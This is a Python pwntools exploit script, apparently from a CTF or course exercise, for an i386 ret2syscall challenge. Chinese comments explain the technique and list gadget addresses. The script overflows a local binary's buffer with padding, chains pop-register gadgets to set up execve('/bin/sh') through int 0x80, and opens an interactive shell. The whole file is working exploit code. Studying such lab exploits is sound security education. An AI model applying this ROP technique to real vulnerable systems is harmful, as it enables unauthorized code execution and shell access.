#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2syscall: 没有 system，直接摆寄存器 + int 0x80 执行 execve("/bin/sh", NULL, NULL)。

i386 execve:
    eax = 11
    ebx = addr("/bin/sh")
    ecx = 0
    edx = 0
    int 0x80

课件 gadget (ctf-wiki 同款静态二进制):
    pop eax; ret             0x080bb196
    pop ecx; pop ebx; ret    0x0806eb91
    pop edx; ret             0x0806eb6a
    int 0x80                 0x08049421
    "/bin/sh"                0x080be408

TODO:
  1. ROPgadget 重新确认 gadget；注意 pop edx 可能是 pop edx; pop ebx; ret。
  2. 确认 /bin/sh 的地址。
"""
from pwn import *
import os

context(arch='i386', os='linux', log_level='debug')

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'src', 'ret2syscall')

POP_EAX     = 0x080bb196
POP_ECX_EBX = 0x0806eb91
POP_EDX     = 0x0806eb6a
INT_80      = 0x08049421
BINSH       = 0x080be408
OFFSET      = 0x6c + 4


def main():
    payload  = b'A' * OFFSET
    payload += p32(POP_EAX) + p32(11)
    payload += p32(POP_ECX_EBX) + p32(0) + p32(BINSH)
    payload += p32(POP_EDX) + p32(0)
    payload += p32(INT_80)

    sh = process(BIN)
    sh.sendline(payload)
    sh.interactive()


if __name__ == '__main__':
    main()
